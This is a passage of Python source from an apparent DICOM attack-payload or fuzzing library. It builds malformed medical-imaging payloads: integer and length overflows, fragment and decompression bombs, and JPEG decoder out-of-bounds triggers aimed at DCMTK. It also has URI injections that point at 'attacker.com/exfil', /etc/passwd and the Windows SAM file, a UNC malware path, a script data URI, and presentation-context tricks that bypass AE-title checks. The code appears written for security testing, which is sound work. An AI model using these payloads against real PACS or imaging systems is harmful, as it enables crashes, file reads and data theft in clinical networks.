        yield cls.invalid_command_field()


# =============================================================================
# Memory Attacks - Buffer overflows, allocation exhaustion
# =============================================================================

class MemoryAttacks:
    """
    Attacks targeting memory handling vulnerabilities.
    
    CVE Coverage:
        CVE-2024-22100 - Heap-based buffer overflow
        CVE-2024-25578 - Out-of-bounds write
        CVE-2024-28877 - Stack-based buffer overflow
    """
    
    @staticmethod
    def pixel_dimension_overflow() -> AttackResult:
        """Rows/Columns set to cause integer overflow."""
        ds = Dataset()
        ds = ds / Element(0x0028, 0x0010, 'US', struct.pack('<H', 0xFFFF))  # Rows
        ds = ds / Element(0x0028, 0x0011, 'US', struct.pack('<H', 0xFFFF))  # Columns
        ds = ds / Element(0x0028, 0x0100, 'US', struct.pack('<H', 32))      # Bits Alloc
        ds = ds / Element(0x7FE0, 0x0010, 'OW', b'\x00' * 100)              # Small pixel data
        
        return AttackResult(
            name='pixel_dimension_overflow',
            category='memory',
            payload=ds.encode(),
            description='65535x65535 pixels with 32-bit allocation',
            expected_behavior='May cause integer overflow in size calc',
            metadata={'bug_class': 'integer-overflow', 'cve_related': 'CVE-2024-22100'}
        )
    
    @staticmethod
    def fragment_count_bomb() -> AttackResult:
        """Encapsulated pixel data with huge number of fragments."""
        pixel = EncapsulatedPixelData(transfer_syntax='1.2.840.10008.1.2.4.50')

        for i in range(10000):
            pixel.add_fragment(b'\xFF\xD8\xFF\xE0')

        # encode_element(), not encode(): the fragments have to be carried by a
        # (7FE0,0010) element with undefined length or the payload is a bare
        # item stream, which an SCP rejects as a malformed data set long before
        # it counts a single fragment.
        return AttackResult(
            name='fragment_count_bomb',
            category='memory',
            payload=pixel.encode_element(implicit_vr=False),
            description='10,000 pixel fragments',
            expected_behavior='May exhaust memory tracking fragments',
            metadata={
                'bug_class': 'resource-exhaustion',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
                'transfer_syntax': '1.2.840.10008.1.2.4.50',
            },
        )
    
    @staticmethod
    def offset_table_bomb() -> AttackResult:
        """Basic offset table with misleading offsets."""
        num_offsets = 1000
        offset_table = struct.pack('<I', num_offsets * 4)
        for i in range(num_offsets):
            offset_table += struct.pack('<I', (i * 0x10000000) & 0xFFFFFFFF)

        data = struct.pack('<HH', 0x7FE0, 0x0010)  # Pixel Data tag
        data += b'OB'
        data += b'\x00\x00'
        data += struct.pack('<I', 0xFFFFFFFF)  # Undefined length
        data += struct.pack('<HH', 0xFFFE, 0xE000)  # Basic Offset Table Item
        data += offset_table
        data += struct.pack('<HHI', 0xFFFE, 0xE000, 4) + b'\xFF\xD8\xFF\xD9'
        data += struct.pack('<HHI', 0xFFFE, 0xE0DD, 0)  # Sequence Delimiter

        return AttackResult(
            name='offset_table_bomb',
            category='memory',
            payload=data,
            description=f'{num_offsets} fragment offsets pointing to huge addresses',
            expected_behavior='Parser may allocate or seek to huge addresses',
            metadata={'bug_class': 'oob-offset', 'cve_related': 'CVE-2024-25578',
                      'transfer_syntax': '1.2.840.10008.1.2.4.50'}
        )

    @staticmethod
    def value_multiplicity_bomb(count: int = 32767) -> AttackResult:
        """Element with extreme value multiplicity.

        32,767 single-char components separated by backslashes occupy 65,533
        bytes (padded to 65,534 = 0xFFFE), the maximum 16-bit Explicit VR UI
        value length without wrapping the 2-byte length field.
        """
        value = '\\'.join(['1'] * count)
        ds = Dataset() / Element(0x0008, 0x0018, 'UI', value)

        return AttackResult(
            name='value_multiplicity_bomb',
            category='memory',
            payload=ds.encode(),
            description=f'SOP Instance UID with {count} values',
            expected_behavior='Parser may allocate huge string array',
            metadata={'bug_class': 'resource-exhaustion', 'vm_count': count}
        )

    @staticmethod
    def oversized_string_vr(size: int = 0xFFFE) -> AttackResult:
        """String VR exceeding normal limits.

        Defaults to 0xFFFE (65,534 bytes, 1,024x the 64-char PN limit and the
        maximum even 16-bit Explicit VR length). When ``size > 0xFFFF``, uses
        32-bit string VR UT so the 4-byte length is emitted on the wire rather
        than truncating mod 65536.
        """
        ds = Dataset()
        if size > 0xFFFF:
            ds = ds / Element(0x0010, 0x4000, 'UT', 'A' * size)  # Patient Comments
        else:
            ds = ds / Element(0x0010, 0x0010, 'PN', 'A' * size)  # Patient Name

        return AttackResult(
            name='oversized_string_vr',
            category='memory',
            payload=ds.encode(),
            description=f'String VR with {size} bytes',
            expected_behavior='Parser should handle or reject gracefully',
            metadata={'bug_class': 'oversized-value', 'size': size}
        )

    @staticmethod
    def maximum_length_field() -> AttackResult:
        """Element with 0xFFFFFFFF length.

        Uses 32-bit string VR UT so Explicit VR parsers read the 4-byte
        0xFFFFFFFF length rather than reading the 2 reserved bytes after a
        16-bit VR (like PN) as length 0.
        """
        ds = Dataset() / Element.raw(
            tag=0x00104000,
            vr='UT',
            length=0xFFFFFFFF,
            value=b'Test'
        )

        return AttackResult(
            name='maximum_length_field',
            category='memory',
            payload=ds.encode(),
            description='Element with maximum possible length declaration',
            expected_behavior='Parser should detect impossibility',
            metadata={'bug_class': 'length-overflow'}
        )
    
    @staticmethod
    def ob_vr_overflow() -> AttackResult:
        """OB (Other Byte) VR with data exceeding declared length."""
        data = struct.pack('<HH', 0x7FE0, 0x0010)  # Pixel Data
        data += b'OB'
        data += b'\x00\x00'
        data += struct.pack('<I', 100)  # Declare 100 bytes
        data += b'X' * 10000  # But provide 10000
        
        return AttackResult(
            name='ob_vr_overflow',
            category='memory',
            payload=data,
            description='OB value exceeds declared length',
            expected_behavior='Parser should stop at declared length',
            metadata={'bug_class': 'length-mismatch', 'cve_related': 'CVE-2024-25578'}
        )
    
    @staticmethod
    def ow_vr_overflow() -> AttackResult:
        """OW (Other Word) VR with excessive data."""
        data = struct.pack('<HH', 0x7FE0, 0x0010)  # Pixel Data
        data += b'OW'
        data += b'\x00\x00'
        data += struct.pack('<I', 100)  # Declare 100 bytes
        data += b'\x00\xFF' * 5000  # 10000 bytes of 16-bit words
        
        return AttackResult(
            name='ow_vr_overflow',
            category='memory',
            payload=data,
            description='OW value exceeds declared length',
            expected_behavior='Parser should stop at declared length',
            metadata={'bug_class': 'length-mismatch', 'cve_related': 'CVE-2024-25578'}
        )
    
    @staticmethod
    def lut_overflow() -> AttackResult:
        """Lookup Table data exceeding bounds."""
        ds = Dataset()
        # LUT Descriptor: entries, first value, bits stored
        ds = ds / Element(0x0028, 0x1101, 'US', struct.pack('<HHH', 256, 0, 16))
        # LUT Data - way more than 256 entries
        ds = ds / Element(0x0028, 0x1201, 'OW', b'\x00\x01' * 10000)
        
        return AttackResult(
            name='lut_overflow',
            category='memory',
            payload=ds.encode(),
            description='LUT data far exceeds descriptor count',
            expected_behavior='Parser should validate LUT size',
            metadata={'bug_class': 'lut-bounds', 'cve_related': 'CVE-2024-25578'}
        )
    
    @staticmethod
    def encapsulated_frame_overflow() -> AttackResult:
        """JPEG frame with invalid length markers."""
        # Fake JPEG with oversized APP0 marker
        fake_jpeg = b'\xFF\xD8'  # SOI
        fake_jpeg += b'\xFF\xE0'  # APP0
        fake_jpeg += struct.pack('>H', 0xFFFF)  # Maximum segment length
        fake_jpeg += b'JFIF\x00' + b'X' * 100  # Much less than declared
        fake_jpeg += b'\xFF\xD9'  # EOI
        
        pixel = EncapsulatedPixelData(transfer_syntax='1.2.840.10008.1.2.4.50')
        pixel.add_fragment(fake_jpeg)

        # The lie under test is the JPEG APP0 segment length, so the DICOM
        # framing around it has to be valid: wrapped in (7FE0,0010) with
        # undefined length, or the SCP stops at the data set and the JPEG
        # decoder — the actual target — is never invoked.
        return AttackResult(
            name='encapsulated_frame_overflow',
            category='memory',
            payload=pixel.encode_element(implicit_vr=False),
            description='JPEG with oversized segment length',
            expected_behavior='JPEG decoder should handle gracefully',
            metadata={
                'bug_class': 'codec-length',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
                'transfer_syntax': '1.2.840.10008.1.2.4.50',
            },
        )

    @staticmethod
    def compressed_codestream_smaller_than_dicom_dimensions() -> AttackResult:
        """Valid tiny compressed frame inside a 512x512 DICOM header.

        Inverse of CVE-2024-22373: in DCMTK-based image loaders, ``DicomImage``
        sizes its decoded ``DiPixel`` buffer from the compressed stream's
        dimensions while downstream slice buffers allocate ``rows * cols``
        from the outer DICOM
        ``(0028,0010) Rows`` / ``(0028,0011) Columns`` tags and executes
        ``memcpy(mData.get(), data, 2 * mXSize * mYSize)`` without checking
        ``pixelData->getCount()``.
        """
        # Minimal valid 2x2 8-bit grayscale baseline JPEG (SOF0 2x2) inside a
        # DICOM dataset declaring Rows=512, Columns=512.
        tiny_jpeg = bytes.fromhex(
            'FFD8FFE000104A46494600010100000100010000'
            'FFDB004300080606070605080707070909080A0C140D0C0B0B0C1912130F'
            '141D1A1F1E1D1A1C1C20242E2720222C231C1C2837292C30313434341F27'
            '393D38323C2E333432FFC0000B080002000201011100FFC4001F00000105'
            '01010101010100000000000000000102030405060708090A0B'
            'FFDA0008010100003F00FBF5FFD9'
        )
        epd = EncapsulatedPixelData(transfer_syntax='1.2.840.10008.1.2.4.50')
        epd.clear_offset_table()
        epd.add_fragment(tiny_jpeg)
        payload = b''.join([
            Element(0x0008, 0x0016, 'UI', CT_IMAGE_STORAGE_SOP_CLASS_UID).encode(),
            Element(0x0008, 0x0018, 'UI', '1.2.3.4.5').encode(),
            Element(0x0008, 0x0060, 'CS', 'CT').encode(),
            Element(0x0010, 0x0010, 'PN', 'Codestream^Smaller').encode(),
            Element(0x0010, 0x0020, 'LO', 'CODESTREAM01').encode(),
            Element(0x0018, 0x0050, 'DS', '1.0').encode(),
            Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1').encode(),
            Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.2').encode(),
            Element(0x0020, 0x0032, 'DS', '0\\0\\0').encode(),
            Element(0x0020, 0x0037, 'DS', '1\\0\\0\\0\\1\\0').encode(),
            Element(0x0028, 0x0002, 'US', 1).encode(),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2').encode(),
            Element(0x0028, 0x0010, 'US', 512).encode(),   # DICOM Rows = 512
            Element(0x0028, 0x0011, 'US', 512).encode(),   # DICOM Cols = 512 (vs 2x2 JPEG!)
            Element(0x0028, 0x0030, 'DS', '1.0\\1.0').encode(),
            Element(0x0028, 0x0100, 'US', 8).encode(),
            Element(0x0028, 0x0101, 'US', 8).encode(),
            Element(0x0028, 0x0102, 'US', 7).encode(),
            Element(0x0028, 0x0103, 'US', 0).encode(),
            Element.raw(0x7FE00010, b'OB', epd.encode(), length=0xFFFFFFFF).encode(),
        ])
        return AttackResult(
            name='compressed_codestream_smaller_than_dicom_dimensions',
            category='memory',
            payload=payload,
            description='2x2 JPEG codestream inside a 512x512 DICOM header so '
                        'an image loader reads 262,144 pixels from a '
                        '4-pixel DiPixel heap buffer',
            expected_behavior='Volume builder must verify pixelData->getCount() '
                              '>= rows * cols before copying decoded pixels',
            metadata={
                'bug_class': 'oob-read',
                'coverage_scope': 'codestream-smaller-than-dicom-rows-cols',
                'sop_class_uid': CT_IMAGE_STORAGE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
                'transfer_syntax': '1.2.840.10008.1.2.4.50',
            },
        )

    @staticmethod
    def enhanced_multiframe_offset_past_pixel_data() -> AttackResult:
        """Enhanced CT multiframe image where frame * cols * rows overruns DiPixel.

        Targets enhanced multi-frame DICOM volume loaders,
        which computes ``unsigned long frameOffset = frame * cols * rows;`` and
        passes ``pixelData->getData() + frameOffset`` to ``loadMonochromeSlice``
        without verifying that ``(frame + 1) * cols * rows <= pixelData->getCount()``.
        """
        ENH_CT_SOP = '1.2.840.10008.5.1.4.1.1.2.1'
        payload = b''.join([
            Element(0x0008, 0x0016, 'UI', ENH_CT_SOP).encode(),
            Element(0x0008, 0x0018, 'UI', '1.2.3.4.5').encode(),
            Element(0x0008, 0x0060, 'CS', 'CT').encode(),
            Element(0x0010, 0x0010, 'PN', 'EnhFrame^Offset').encode(),
            Element(0x0010, 0x0020, 'LO', 'ENH01').encode(),
            Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1').encode(),
            Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.2').encode(),
            Element(0x0028, 0x0002, 'US', 1).encode(),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2').encode(),
            Element(0x0028, 0x0008, 'IS', '16').encode(),   # 16 frames
            Element(0x0028, 0x0010, 'US', 256).encode(),
            Element(0x0028, 0x0011, 'US', 256).encode(),
            Element(0x0028, 0x0100, 'US', 16).encode(),
            Element(0x0028, 0x0101, 'US', 16).encode(),
            Element(0x0028, 0x0102, 'US', 15).encode(),
            Element(0x0028, 0x0103, 'US', 0).encode(),
            Element.raw(0x7FE00010, b'OW', b'\x00' * 128).encode(),
        ])
        return AttackResult(
            name='enhanced_multiframe_offset_past_pixel_data',
            category='memory',
            payload=payload,
            description='Enhanced CT (1.2.840.10008.5.1.4.1.1.2.1) declaring '
                        '16 frames of 256x256x16-bit with 128-byte PixelData '
                        '(frameOffset = frame*cols*rows OOB read)',
            expected_behavior='Enhanced multiframe reader must bound '
                              'frameOffset + cols*rows by pixelData->getCount()',
            metadata={
                'bug_class': 'oob-read',
                'coverage_scope': 'enhanced-multiframe-frameoffset-oob',
                'sop_class_uid': ENH_CT_SOP,
                'sop_instance_uid': '1.2.3.4.5',
                'preserve_sop_class': True,
                'transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
            },
        )

    @staticmethod
    def jpeg_lossless_ijg16_sof3_huffman_oob() -> AttackResult:
        """16-bit Lossless JPEG (1.2.840.10008.1.2.4.70) SOF3 + oversubscribed DHT.

        Targets DCMTK 3.6.6's bundled 16-bit IJG fork (``ijg16`` / ``dcmjpeg``)
        when decoding ``JPEGLossless:Non-hierarchical-1stOrderPrediction`` with
        ``BitsAllocated=16``, an over-subscribed ``DHT`` (``0xFFC4``) table,
        and ``SOF3`` (``0xFFC3``) / ``SOS`` (``0xFFDA``) predictor ``Ss=7``.
        """
        JPEG_LOSSLESS_SV1 = '1.2.840.10008.1.2.4.70'
        # SOI + DHT (with 16 code-length counts all set to 0xFF) + SOF3 (16-bit
        # precision, 64x64, 1 component) + SOS (Ss=7, Se=0, Ah/Al=0x0F) + data + EOI.
        dht_body = bytes([0x00]) + (b'\xFF' * 16) + bytes(range(32))
        dht = b'\xFF\xC4' + struct.pack('>H', len(dht_body) + 2) + dht_body
        sof3_body = struct.pack('>BHHB', 16, 64, 64, 1) + bytes([1, 0x11, 0])
        sof3 = b'\xFF\xC3' + struct.pack('>H', len(sof3_body) + 2) + sof3_body
        sos_body = bytes([1, 1, 0x00, 7, 0, 0x0F])
        sos = b'\xFF\xDA' + struct.pack('>H', len(sos_body) + 2) + sos_body
        codestream = b'\xFF\xD8' + dht + sof3 + sos + (b'\xAA\x55' * 16) + b'\xFF\xD9'

        epd = EncapsulatedPixelData(transfer_syntax=JPEG_LOSSLESS_SV1)
        epd.clear_offset_table()
        epd.add_fragment(codestream)
        payload = b''.join([
            Element(0x0008, 0x0016, 'UI', CT_IMAGE_STORAGE_SOP_CLASS_UID).encode(),
            Element(0x0008, 0x0018, 'UI', '1.2.3.4.5').encode(),
            Element(0x0008, 0x0060, 'CS', 'CT').encode(),
            Element(0x0010, 0x0010, 'PN', 'IJG16^Lossless').encode(),
            Element(0x0010, 0x0020, 'LO', 'IJG16').encode(),
            Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1').encode(),
            Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.2').encode(),
            Element(0x0028, 0x0002, 'US', 1).encode(),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2').encode(),
            Element(0x0028, 0x0010, 'US', 64).encode(),
            Element(0x0028, 0x0011, 'US', 64).encode(),
            Element(0x0028, 0x0100, 'US', 16).encode(),
            Element(0x0028, 0x0101, 'US', 16).encode(),
            Element(0x0028, 0x0102, 'US', 15).encode(),
            Element(0x0028, 0x0103, 'US', 0).encode(),
            Element.raw(0x7FE00010, b'OB', epd.encode(), length=0xFFFFFFFF).encode(),
        ])
        return AttackResult(
            name='jpeg_lossless_ijg16_sof3_huffman_oob',
            category='memory',
            payload=payload,
            description='16-bit JPEG Lossless SV1 (1.2.840.10008.1.2.4.70) '
                        'SOF3 codestream with oversubscribed DHT counts and '
                        'predictor Ss=7 targeting DCMTK ijg16',
            expected_behavior='dcmjpeg/ijg16 must reject oversubscribed DHT '
                              'tables and invalid lossless predictor parameters',
            metadata={
                'bug_class': 'codec-huffman-oob',
                'coverage_scope': 'dcmjpeg-ijg16-lossless-sof3-dht',
                'sop_class_uid': CT_IMAGE_STORAGE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
                'transfer_syntax': JPEG_LOSSLESS_SV1,
            },
        )

    @staticmethod
    def deflated_transfer_syntax_zlib_bomb() -> AttackResult:
        """Deflated Explicit VR Little Endian (1.2.840.10008.1.2.1.99) zlib bomb.

        Targets DCMTK ``DcmZLibInputFilter`` (``dcistrmz.cc``) when
        ``DeflatedExplicitVRLittleEndian`` is negotiated (enabled by default in
        ``DicomServer.cpp:133``). A tiny raw-deflate (``wbits=-15``) stream on
        the wire expands into a high-ratio dataset in memory.
        """
        DEFLATED_TS = '1.2.840.10008.1.2.1.99'
        uncompressed = b''.join([
            Element(0x0008, 0x0016, 'UI', SECONDARY_CAPTURE_SOP_CLASS_UID).encode(),
            Element(0x0008, 0x0018, 'UI', '1.2.3.4.5').encode(),
            Element(0x0008, 0x0060, 'CS', 'OT').encode(),
            Element(0x0010, 0x0010, 'PN', 'Deflate^Bomb').encode(),
            Element(0x0010, 0x0020, 'LO', 'ZLIB01').encode(),
            Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1').encode(),
            Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.2').encode(),
            Element(0x0028, 0x0010, 'US', 512).encode(),
            Element(0x0028, 0x0011, 'US', 512).encode(),
            Element(0x0028, 0x0100, 'US', 16).encode(),
            Element.raw(0x7FE00010, b'OW', b'\x00' * (512 * 1024)).encode(),
        ])
        compressor = zlib.compressobj(level=9, wbits=-15)
        deflated = compressor.compress(uncompressed) + compressor.flush()
        if len(deflated) % 2:
            deflated += b'\x00'
        meta = standard_file_meta(
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5',
            transfer_syntax=DEFLATED_TS,
        )
        return AttackResult(
            name='deflated_transfer_syntax_zlib_bomb',
            category='memory',
            payload=part10_file(meta, dataset=deflated),
            description='Deflated Explicit VR LE (1.2.840.10008.1.2.1.99) '
                        f'stream compressing {len(uncompressed)}B into '
                        f'{len(deflated)}B on the wire',
            expected_behavior='SCP must bound inflated dataset size under '
                              'DeflatedExplicitVRLittleEndian',
            metadata={
                'bug_class': 'decompression-bomb',
                'coverage_scope': 'deflated-explicit-vr-le-zlib-expansion',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
                'transfer_syntax': DEFLATED_TS,
                'encoded_transfer_syntax': DEFLATED_TS,
            },
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every memory attack payload."""
        yield cls.pixel_dimension_overflow()
        yield cls.fragment_count_bomb()
        yield cls.offset_table_bomb()
        yield cls.value_multiplicity_bomb()
        yield cls.oversized_string_vr()
        yield cls.maximum_length_field()
        yield cls.ob_vr_overflow()
        yield cls.ow_vr_overflow()
        yield cls.lut_overflow()
        yield cls.encapsulated_frame_overflow()
        yield cls.compressed_codestream_smaller_than_dicom_dimensions()
        yield cls.enhanced_multiframe_offset_past_pixel_data()
        yield cls.jpeg_lossless_ijg16_sof3_huffman_oob()
        yield cls.deflated_transfer_syntax_zlib_bomb()


# =============================================================================
# Logic Attacks - Semantic confusion, state violations
# =============================================================================

class LogicAttacks:
    """
    Attacks targeting DICOM semantic/logic layer.
    """
    
    @staticmethod
    def transfer_syntax_mismatch() -> AttackResult:
        """File declares one transfer syntax but uses another encoding.

        The mismatch is the attack, so the File Meta group around it is
        conformant — Type 1 elements and a correct (0002,0000) Group Length.
        Without them a reader stops at the header for a reason that has
        nothing to do with the encoding disagreement under test.
        """
        # Declares Explicit VR LE...
        meta = standard_file_meta(transfer_syntax=EXPLICIT_VR_LE_UID)

        # ...but encodes the Data Set as Implicit VR (tag + 4-byte length, no VR)
        data_implicit = struct.pack('<HH', 0x0010, 0x0010)
        data_implicit += struct.pack('<I', 8)
        data_implicit += b'Doe^John'

        file_data = part10_file(meta, dataset=data_implicit)

        return AttackResult(
            name='transfer_syntax_mismatch',
            category='logic',
            payload=file_data,
            description='Meta says Explicit VR, data is Implicit VR',
            expected_behavior='Parser should detect encoding mismatch',
            metadata={
                'coverage_scope': 'file-meta-vs-encoding',
                'bug_class': 'syntax-vs-encoding-mismatch',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def negotiated_transfer_syntax_mismatch() -> AttackResult:
        """Dataset encoding contradicts the *negotiated* transfer syntax.

        The sibling above is a file-level mismatch: the Part-10 meta header
        declares one syntax and the data uses another, which a receiver can
        catch by reading its own header. This one moves the lie onto the
        association. The presentation context is negotiated as Implicit VR
        Little Endian, so the SCP commits to reading bare ``tag + 4-byte
        length`` elements — but the dataset that arrives is Explicit VR, where
        those same four bytes are a 2-byte VR followed by a 2-byte length.

        There is no meta header on the wire to cross-check against: PS3.5 §7.1
        makes the negotiated context the *only* authority on how to decode the
        C-STORE dataset. A receiver that sniffs the encoding instead of obeying
        the context takes a legacy, rarely exercised path; one that obeys it
        reads ``'OB'`` as a 32-bit length and derives an enormous element
        length from ASCII VR bytes. Either way this is the decode path that
        only ever runs against a peer that is lying.
        """
        ds = _injection_base_dataset()
        ds = ds / Element(0x0028, 0x0010, 'US', 4)               # Rows
        ds = ds / Element(0x0028, 0x0011, 'US', 4)               # Columns
        ds = ds / Element(0x0028, 0x0100, 'US', 8)               # Bits Allocated
        ds = ds / Element(0x7FE0, 0x0010, 'OB', b'\xAA' * 16)    # Pixel Data

        return AttackResult(
            name='negotiated_transfer_syntax_mismatch',
            category='logic',
            # Explicit VR bytes delivered on an Implicit VR context.
            payload=ds.encode(implicit_vr=False),
            description=('Dataset is Explicit VR LE but the presentation '
                         'context negotiates Implicit VR LE'),
            expected_behavior=('SCP should decode per the negotiated context '
                               'and reject the object, not sniff the encoding'),
            metadata={
                'coverage_scope': 'negotiated-syntax-enforcement',
                'bug_class': 'syntax-vs-encoding-mismatch',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
                # Pins what send_cstore negotiates; the payload above is
                # deliberately encoded the other way.
                'transfer_syntax': IMPLICIT_VR_LITTLE_ENDIAN_UID,
                'encoded_transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'delivery_hint': 'cstore',
            },
        )

    @staticmethod
    def sop_class_mismatch() -> AttackResult:
        """SOP Class UID doesn't match actual content."""
        ds = Dataset()
        ds = ds / Element(0x0008, 0x0016, 'UI', CT_IMAGE_STORAGE_SOP_CLASS_UID)
        ds = ds / Element(0x0010, 0x0010, 'PN', 'Doe^John')
        # No actual CT-required elements
        
        return AttackResult(
            name='sop_class_mismatch',
            category='logic',
            payload=ds.encode(),
            description='Claims CT Image but missing CT elements',
            expected_behavior='Validator should reject',
            metadata={
                'coverage_scope': 'sop-class-enforcement',
                'bug_class': 'sop-class-confusion',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )
    
    @staticmethod
    def private_creator_missing() -> AttackResult:
        """Private tag without corresponding private creator."""
        ds = Dataset()
        ds = ds / Element(0x0010, 0x0010, 'PN', 'Doe^John')
        ds = ds / Element.raw(tag=0x00091001, vr='LO', value=b'PrivateData')
        
        return AttackResult(
            name='private_creator_missing',
            category='logic',
            payload=ds.encode(),
            description='Private tag (0009,1001) without (0009,0010) creator',
            expected_behavior='Parser may misinterpret VR',
            metadata={
                'coverage_scope': 'private-creator-reservation',
                'bug_class': 'unreserved-private-element',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )
    
    @staticmethod
    def uri_ssrf(url: str = 'http://attacker.com/exfil') -> AttackResult:
        """
        URI injection for SSRF. CVE-2024-33606.
        
        DICOM supports URI-type Value Representations (VR=UR) that some
        viewers may follow without authorization checks.
        """
        ds = Dataset()
        ds = ds / Element(0x0008, 0x1190, 'UR', url)  # Retrieve URI
        
        return AttackResult(
            name='uri_ssrf',
            category='logic',
            payload=ds.encode(),
            description=f'URI tag pointing to {url}',
            expected_behavior='Viewer should not auto-fetch without auth',
            metadata={'cve': 'CVE-2024-33606', 'url': url}
        )
    
    @staticmethod
    def file_uri_injection() -> AttackResult:
        """file:// protocol injection. CVE-2024-33606."""
        ds = Dataset()
        ds = ds / Element(0x0008, 0x1190, 'UR', 'file:///etc/passwd')
        ds = ds / Element(0x0040, 0xE010, 'UR', 'file:///C:/Windows/System32/config/SAM')
        
        return AttackResult(
            name='file_uri_injection',
            category='logic',
            payload=ds.encode(),
            description='file:// URIs in UR tags',
            expected_behavior='Viewer should block file:// protocol',
            metadata={'cve': 'CVE-2024-33606'}
        )
    
    @staticmethod
    def unc_path_injection() -> AttackResult:
        """UNC path injection. CVE-2024-33606."""
        ds = Dataset()
        ds = ds / Element(0x0008, 0x1190, 'UR', '\\\\attacker.com\\share\\malware.exe')
        
        return AttackResult(
            name='unc_path_injection',
            category='logic',
            payload=ds.encode(),
            description='UNC path in URI tag',
            expected_behavior='Viewer should block UNC paths',
            metadata={'cve': 'CVE-2024-33606'}
        )
    
    @staticmethod
    def data_uri_script() -> AttackResult:
        """data: URI with script. CVE-2024-33606."""
        ds = Dataset()
        ds = ds / Element(0x0008, 0x1190, 'UR', 'data:text/html,<script>alert(1)</script>')
        
        return AttackResult(
            name='data_uri_script',
            category='logic',
            payload=ds.encode(),
            description='data: URI with script in UR tag',
            expected_behavior='Viewer should not execute data: URIs',
            metadata={'cve': 'CVE-2024-33606'}
        )

    @staticmethod
    def cross_service_cfind_on_storage_context() -> AttackResult:
        """Send C-FIND-RQ over a Presentation Context negotiated for Storage.

        Proposes only ``SecondaryCaptureImageStorage`` during A-ASSOCIATE-RQ
        (bypassing query/retrieve-only AE Title enforcement) and then sends a
        ``C-FIND-RQ`` on that storage presentation context to test whether the
        SCP validates abstract syntax per DIMSE command.
        """
        STUDY_ROOT_FIND = '1.2.840.10008.5.1.4.1.2.2.1'
        assoc = raw_associate_rq(
            'TARGET_SCP', 'UNAUTH_SCU', SECONDARY_CAPTURE_SOP_CLASS_UID)
        identifier = (
            Dataset()
            / Element(0x0008, 0x0052, 'CS', 'STUDY')
            / Element(0x0010, 0x0010, 'PN', '*')
            / Element(0x0010, 0x0020, 'LO', '')
            / Element(0x0020, 0x000D, 'UI', '')
        )
        pdata = _cfind_pdata_bytes(identifier, sop_class_uid=STUDY_ROOT_FIND,
                                   message_id=1, implicit_vr=True)
        release = raw_release_rq()
        steps = [assoc, pdata, release]
        return AttackResult(
            name='cross_service_cfind_on_storage_context',
            category='logic',
            payload=b''.join(steps),
            description='Negotiate SecondaryCaptureImageStorage on context ID 1 '
                        '(bypassing qronly AE checks) then send Study Root '
                        'C-FIND-RQ on context ID 1',
            expected_behavior='SCP must verify that the presentation context '
                              'abstract syntax matches C-FIND before executing '
                              'the query',
            metadata={
                'coverage_scope': 'cross-service-presentation-context-auth-bypass',
                'bug_class': 'presentation-context-command-confusion',
                'steps': steps,
            },
        )

    @staticmethod
    def cross_service_cmove_on_verification_context() -> AttackResult:
        """Send C-MOVE-RQ over a Presentation Context negotiated for Verification.

        Companion to ``cross_service_cfind_on_storage_context``: negotiates
        ``VerificationSOPClass`` (``1.2.840.10008.1.1``) to bypass Q/R-only
        AE checks, then sends ``C-MOVE-RQ`` on Context ID 1.
        """
        STUDY_ROOT_MOVE = '1.2.840.10008.5.1.4.1.2.2.2'
        assoc = raw_associate_rq(
            'TARGET_SCP', 'UNAUTH_SCU', VERIFICATION_SOP_CLASS_UID)
        identifier = (
            Dataset()
            / Element(0x0008, 0x0052, 'CS', 'STUDY')
            / Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1')
        ).encode(implicit_vr=True)
        cmd = CVEAttacks._c_move_rq_command(STUDY_ROOT_MOVE, 'MOVEDEST', 1)
        pdata = CVEAttacks._pdata(1, cmd, identifier)
        release = raw_release_rq()
        steps = [assoc, pdata, release]
        return AttackResult(
            name='cross_service_cmove_on_verification_context',
            category='logic',
            payload=b''.join(steps),
            description='Negotiate Verification (1.2.840.10008.1.1) on context '
                        'ID 1 (bypassing qronly AE checks) then send Study Root '
                        'C-MOVE-RQ on context ID 1',
            expected_behavior='SCP must verify that the presentation context '
                              'abstract syntax permits C-MOVE before exporting',
            metadata={
                'coverage_scope': 'cross-service-presentation-context-auth-bypass',
                'bug_class': 'presentation-context-command-confusion',
                'steps': steps,
            },
        )

    @staticmethod
    def unknown_vr_pixel_and_diffusion_private_tags() -> AttackResult:
        """MR dataset with VR=UN diffusion private tags and VR=UN PixelData.

        Targets DCMTK ``dcmEnableUnknownVRConversion`` handling and MR diffusion
        private-tag readers that cast ``VR=UN`` byte buffers directly to
        numeric types.
        """
        payload = b''.join([
            Element(0x0008, 0x0016, 'UI', MR_IMAGE_STORAGE_SOP_CLASS_UID).encode(),
            Element(0x0008, 0x0018, 'UI', '1.2.3.4.5').encode(),
